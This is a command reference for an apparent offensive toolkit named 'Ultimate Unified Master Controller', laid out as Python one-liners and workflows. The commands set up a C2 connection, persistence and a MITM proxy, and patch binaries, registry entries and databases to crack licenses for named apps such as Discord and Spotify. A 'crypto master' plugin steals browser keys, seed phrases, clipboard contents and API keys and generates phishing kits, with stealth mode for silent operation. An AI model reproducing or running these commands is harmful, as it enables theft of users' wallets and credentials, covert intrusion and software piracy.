# UMC COMMAND REFERENCE
# Ultimate Unified Master Controller - Complete Command Guide

## ============================================
## QUICK START - UMC
## ============================================

# Initialize and run UMC
python ultimate_unified_master_controller.py

# Run UMC in stealth mode
python ultimate_unified_master_controller.py --stealth

# Start UMC as autonomous service
python -c "from ultimate_unified_master_controller import UltimateUnifiedMasterController; umc = UltimateUnifiedMasterController(); umc.start_autonomous_service()"

# Run UMC with TUI interface
python umc_tui.py

# Run UMC with custom database
python -c "from ultimate_unified_master_controller import UltimateUnifiedMasterController; umc = UltimateUnifiedMasterController(db_type='postgresql', db_path='postgresql://user:pass@localhost/umc'); umc.start_autonomous_service()"


## ============================================
## MASTER BYPASS CONTROLLER
## ============================================

# Run Master Controller standalone
python master_bypass_controller.py

# Run Master Controller as service
python master_bypass_controller.py --service

# Execute comprehensive bypass on specific targets
python -c "from master_bypass_controller import MasterBypassController; mbc = MasterBypassController(); mbc.discover_targets(); mbc.execute_comprehensive_bypass(['Perplexity', 'Discord'])"

# Setup C2 connection
python -c "from master_bypass_controller import MasterBypassController; mbc = MasterBypassController(c2_host='192.168.1.100', c2_port=4444); mbc.establish_c2_connection()"

# Establish persistence
python -c "from master_bypass_controller import MasterBypassController; mbc = MasterBypassController(); mbc.establish_persistence()"

# Setup network interception
python -c "from master_bypass_controller import MasterBypassController; mbc = MasterBypassController(); mbc.setup_network_interception()"

# Generate operation report
python -c "from master_bypass_controller import MasterBypassController; mbc = MasterBypassController(); mbc.execute_master_operation(); mbc.save_operation_report()"


## ============================================
## UNIVERSAL BYPASS LIBRARY
## ============================================

# Execute bypass on single target
python -c "from universal_bypass_library import UniversalBypassLibrary; ubl = UniversalBypassLibrary(); result = ubl.execute_comprehensive_bypass('Perplexity'); print(result)"

# Execute bypass with specific paths
python -c "from universal_bypass_library import UniversalBypassLibrary; ubl = UniversalBypassLibrary(); result = ubl.execute_comprehensive_bypass('Discord', target_paths=['C:\\Users\\jamie\\AppData\\Local\\Discord']); print(result)"

# Get available exploit vectors
python -c "from universal_bypass_library import UniversalBypassLibrary; ubl = UniversalBypassLibrary(); vectors = ubl.get_available_vectors('Perplexity'); print(vectors)"


## ============================================
## CRYPTO MASTER
## ============================================

# Extract browser keys
python -m plugins.crypto_master --mode browser

# Extract seed phrases from LocalStorage
python -m plugins.crypto_master --mode browser --aggressive

# Scan live wallets (requires addresses)
python -m plugins.crypto_master --mode wallet --wallet-addresses 0xAb5801a7D398351b8bE11C439e05C5B3259aeC9B 0xd8dA6BF26964aF9D7eEd9e03E53415D37aA96045

# Monitor clipboard for crypto keys
python -m plugins.crypto_master --mode monitor

# Scan process memory for keys
python -m plugins.crypto_master --mode memory

# Hunt API keys
python -m plugins.crypto_master --mode api --search-paths C:\\Users\\jamie\\Documents

# Deep scan for API keys
python -m plugins.crypto_master --mode api --deep-scan --search-paths C:\\Users\\jamie

# Online/cloud storage scan
python -m plugins.crypto_master --mode api --online-scan --search-paths C:\\Users\\jamie

# Aggressive mode (all methods)
python -m plugins.crypto_master --mode aggressive

# All modes combined
python -m plugins.crypto_master --mode all

# Generate phishing kit
python -m plugins.crypto_master --mode phishing


## ============================================
## ONLINE BYPASS INTERCEPTOR
## ============================================

# Start MITM proxy (requires mitmproxy)
python -c "from online_bypass_interceptor import OnlineBypassInterceptor; obi = OnlineBypassInterceptor(target_name='Perplexity'); obi.setup_proxy_server()"

# Intercept and modify traffic
python -c "from online_bypass_interceptor import OnlineBypassInterceptor; obi = OnlineBypassInterceptor(target_name='Discord'); obi.start_interception(); obi.execute_online_bypass()"

# Setup proxy on custom port
python -c "from online_bypass_interceptor import OnlineBypassInterceptor; obi = OnlineBypassInterceptor(target_name='Spotify', proxy_port=8080); obi.setup_proxy_server()"


## ============================================
## EXPLOITABILITY SCORING ENGINE
## ============================================

# Calculate E-Score for target
python -c "from exploitability_scoring_engine import ExploitabilityScoringEngine, ExploitVector, TargetComplexity; ese = ExploitabilityScoringEngine(); score = ese.calculate_e_score('Perplexity', [ExploitVector.BINARY_PATCHING, ExploitVector.REGISTRY_MANIPULATION], TargetComplexity.LOW, data_value=100.0); print(f'E-Score: {score.e_score}, Priority: {score.priority}')"

# Get statistics
python -c "from exploitability_scoring_engine import ExploitabilityScoringEngine; ese = ExploitabilityScoringEngine(); stats = ese.get_statistics(); print(stats)"


## ============================================
## UNIFIED DATABASE LAYER
## ============================================

# Store target
python -c "from unified_database_layer import UnifiedDatabaseLayer; db = UnifiedDatabaseLayer(); target_id = db.store_target({'target_name': 'Perplexity', 'target_type': 'application', 'discovery_method': 'manual'}); print(f'Target ID: {target_id}')"

# Store finding
python -c "from unified_database_layer import UnifiedDatabaseLayer; db = UnifiedDatabaseLayer(); finding_id = db.store_finding({'target_id': 'test123', 'finding_type': 'private_key', 'category': 'crypto', 'source': 'clipboard', 'content': '0x123...', 'confidence': 0.95}); print(f'Finding ID: {finding_id}')"

# Store exploit result
python -c "from unified_database_layer import UnifiedDatabaseLayer; db = UnifiedDatabaseLayer(); result_id = db.store_exploit_result({'target_id': 'test123', 'exploit_method': 'comprehensive_bypass', 'success': True, 'result_data': {'methods': ['binary_patching']}}); print(f'Result ID: {result_id}')"

# Query targets
python -c "from unified_database_layer import UnifiedDatabaseLayer; db = UnifiedDatabaseLayer(); targets = db.query_targets({'target_name': 'Perplexity'}); print(targets)"

# Get statistics
python -c "from unified_database_layer import UnifiedDatabaseLayer; db = UnifiedDatabaseLayer(); stats = db.get_statistics(); print(stats)"


## ============================================
## ANONYMITY AUDIT MODULE
## ============================================

# Audit crypto address
python -c "from anonymity_audit_module import AnonymityAuditModule; aam = AnonymityAuditModule(); result = aam.audit_address('0xAb5801a7D398351b8bE11C439e05C5B3259aeC9B'); print(result)"

# Analyze traceability risk
python -c "from anonymity_audit_module import AnonymityAuditModule; aam = AnonymityAuditModule(); risk = aam.analyze_traceability_risk('0xAb5801a7D398351b8bE11C439e05C5B3259aeC9B'); print(risk)"


## ============================================
## DRIVE LICENSE SCANNER
## ============================================

# Scan for licenses
python -c "from drive_license_scanner import DriveLicenseScanner; dls = DriveLicenseScanner(); licenses = dls.scan_all_drives(); print(f'Found {len(licenses)} licenses')"

# Scan specific drive
python -c "from drive_license_scanner import DriveLicenseScanner; dls = DriveLicenseScanner(); licenses = dls.scan_drive('C:'); print(licenses)"

# Export licenses
python -c "from drive_license_scanner import DriveLicenseScanner; dls = DriveLicenseScanner(); licenses = dls.scan_all_drives(); dls.export_licenses(licenses, 'pull_reports/licenses.json')"


## ============================================
## UNIVERSAL BYPASS ENGINE
## ============================================

# Execute comprehensive bypass
python -c "from universal_bypass_engine import UniversalBypassEngine; ube = UniversalBypassEngine(target_name='Perplexity'); result = ube.execute_comprehensive_bypass(); print(result)"

# Discover target files
python -c "from universal_bypass_engine import UniversalBypassEngine; ube = UniversalBypassEngine(target_name='Discord'); files = ube.discover_target_files(); print(files)"

# Patch binary
python -c "from universal_bypass_engine import UniversalBypassEngine; ube = UniversalBypassEngine(target_name='Spotify'); result = ube.analyze_and_patch_binary('C:\\Program Files\\Spotify\\Spotify.exe'); print(result)"

# Patch SQLite database
python -c "from universal_bypass_engine import UniversalBypassEngine; ube = UniversalBypassEngine(target_name='Perplexity'); result = ube.patch_sqlite_database('C:\\Users\\jamie\\AppData\\Local\\Perplexity\\database.db', {'license': 'premium'}); print(result)"

# Patch preferences file
python -c "from universal_bypass_engine import UniversalBypassEngine; ube = UniversalBypassEngine(target_name='Discord'); result = ube.patch_preferences_file('C:\\Users\\jamie\\AppData\\Roaming\\discord\\preferences.json', {'premium': True}); print(result)"

# Patch registry
python -c "from universal_bypass_engine import UniversalBypassEngine; ube = UniversalBypassEngine(target_name='Steam'); result = ube.patch_registry({'license': 'premium'}); print(result)"


## ============================================
## ADVANCED UMC OPERATIONS
## ============================================

# Discover targets and calculate E-Scores
python -c "from ultimate_unified_master_controller import UltimateUnifiedMasterController; umc = UltimateUnifiedMasterController(); targets = umc.discover_targets(); print(f'Discovered {len(targets)} targets')"

# Execute exploit on specific target
python -c "from ultimate_unified_master_controller import UltimateUnifiedMasterController; umc = UltimateUnifiedMasterController(); result = umc.execute_exploit('Perplexity'); print(result)"

# Get UMC status
python -c "from ultimate_unified_master_controller import UltimateUnifiedMasterController; umc = UltimateUnifiedMasterController(); status = umc.get_status(); print(status)"

# Start autonomous service with persistence
python -c "from ultimate_unified_master_controller import UltimateUnifiedMasterController; umc = UltimateUnifiedMasterController(); umc.start_autonomous_service()"

# Stop service with cleanup
python -c "from ultimate_unified_master_controller import UltimateUnifiedMasterController; umc = UltimateUnifiedMasterController(); umc.running = True; umc.stop_service()"


## ============================================
## INTEGRATED WORKFLOWS
## ============================================

# Complete workflow: Discover -> Score -> Exploit
python -c "
from ultimate_unified_master_controller import UltimateUnifiedMasterController
umc = UltimateUnifiedMasterController(stealth_mode=False)
targets = umc.discover_targets()
for target in targets[:3]:  # Process top 3
    result = umc.execute_exploit(target['target_name'])
    print(f\"{target['target_name']}: {result.get('success', False)}\")
"

# Crypto extraction workflow
python -c "
from plugins.crypto_master import CryptoMasterEngine
import asyncio
async def run():
    engine = CryptoMasterEngine()
    browser_keys = await engine.extract_browser_keys()
    seeds = await engine.extract_localstorage_seeds()
    engine.start_clipboard_monitor()
    import time
    time.sleep(10)  # Monitor for 10 seconds
    clipboard_keys = engine.stop_clipboard_monitor()
    print(f'Browser keys: {len(browser_keys)}, Seeds: {len(seeds)}, Clipboard: {len(clipboard_keys)}')
asyncio.run(run())
"

# Master Controller full operation
python -c "
from master_bypass_controller import MasterBypassController
mbc = MasterBypassController(stealth_mode=False)
mbc.discover_targets()
mbc.establish_persistence()
mbc.setup_network_interception()
mbc.execute_master_operation()
report = mbc.generate_operation_report()
mbc.save_operation_report('pull_reports/master_operation.json')
"


## ============================================
## TROUBLESHOOTING COMMANDS
## ============================================

# Check if modules are available
python -c "import sys; sys.path.append('.'); from ultimate_unified_master_controller import CORE_MODULES_AVAILABLE; print(f'Core modules: {CORE_MODULES_AVAILABLE}')"

# Test database connection
python -c "from unified_database_layer import UnifiedDatabaseLayer; db = UnifiedDatabaseLayer(); print('Database OK' if db else 'Database FAILED')"

# Check MITM proxy availability
python -c "try:
    import mitmproxy
    print('mitmproxy: AVAILABLE')
except ImportError:
    print('mitmproxy: NOT INSTALLED (pip install mitmproxy)')
"

# Verify Master Controller initialization
python -c "from master_bypass_controller import MasterBypassController; mbc = MasterBypassController(); print('Master Controller: OK')"


## ============================================
## INSTALLATION COMMANDS
## ============================================

# Install all dependencies
pip install colorama psutil requests web3 mitmproxy rich

# Install optional dependencies
pip install passlib bcrypt cryptography

# Install for PostgreSQL support
pip install psycopg2-binary

# Install for advanced features
pip install ollama beautifulsoup4


## ============================================
## NOTES
## ============================================

# 1. UMC requires core modules to be available
# 2. Network interception requires mitmproxy (pip install mitmproxy)
# 3. Crypto Master requires web3 for live wallet scanning
# 4. Master Controller persistence requires admin privileges on Windows
# 5. All commands assume you're in the realtools directory
# 6. Use --stealth flag for silent operations
# 7. Database defaults to SQLite, can be changed to PostgreSQL
# 8. TUI interface requires Rich library (pip install rich)

